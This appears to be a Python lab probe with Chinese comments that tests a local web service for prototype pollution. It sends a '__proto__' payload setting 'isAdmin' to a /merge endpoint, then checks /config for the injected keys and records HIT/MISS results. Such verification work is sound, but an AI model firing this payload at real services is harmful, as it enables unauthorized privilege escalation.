#!/usr/bin/env python3
"""
pollution_probe.py -u http://127.0.0.1:18087 [--out out-pp]

原型污染探测（stdlib only）：向 /merge 提交 {"__proto__": {...}}，再读 /config
看被污染的键是否落进"原型"并影响新对象。基线：污染前 /config 无该键。
"""
import argparse, http.client, json, os, sys, urllib.parse


def req(host, port, method, path, body=None, headers=None):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        r = conn.getresponse()
        return r.status, r.read().decode("utf-8", "ignore")
    finally:
        conn.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--out", default="out-pp")
    args = ap.parse_args()
    u = urllib.parse.urlparse(args.url if "//" in args.url else "http://" + args.url)
    host, port = u.hostname or "127.0.0.1", u.port or 80
    marker = "polluted-by-probe"
    findings = []

    # 基线：污染前 marker 不存在
    st, body = req(host, port, "GET", "/config")
    findings.append({"check": "基线：污染前键不存在", "verdict": "HIT" if marker not in body else "MISS",
                     "evidence": body[:100]})

    # 污染：__proto__ 合并无守卫
    payload = json.dumps({"__proto__": {"isAdmin": True, "trace": marker}})
    st, body = req(host, port, "POST", "/merge", body=payload, headers={"Content-Type": "application/json"})
    findings.append({"check": "merge 接受 __proto__ 键", "verdict": "HIT" if st == 200 else "MISS",
                     "evidence": "status=" + str(st) + " " + body[:80]})

    # 验证：新对象继承污染键
    st, body = req(host, port, "GET", "/config")
    obj = {}
    try:
        obj = json.loads(body)
    except Exception:
        pass
    cfg = obj.get("config", {})
    landed = cfg.get("trace") == marker and cfg.get("isAdmin") is True
    findings.append({"check": "污染落进原型并影响新对象", "verdict": "HIT" if landed else "MISS",
                     "evidence": body[:120]})

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 3 else 1


if __name__ == "__main__":
    sys.exit(main())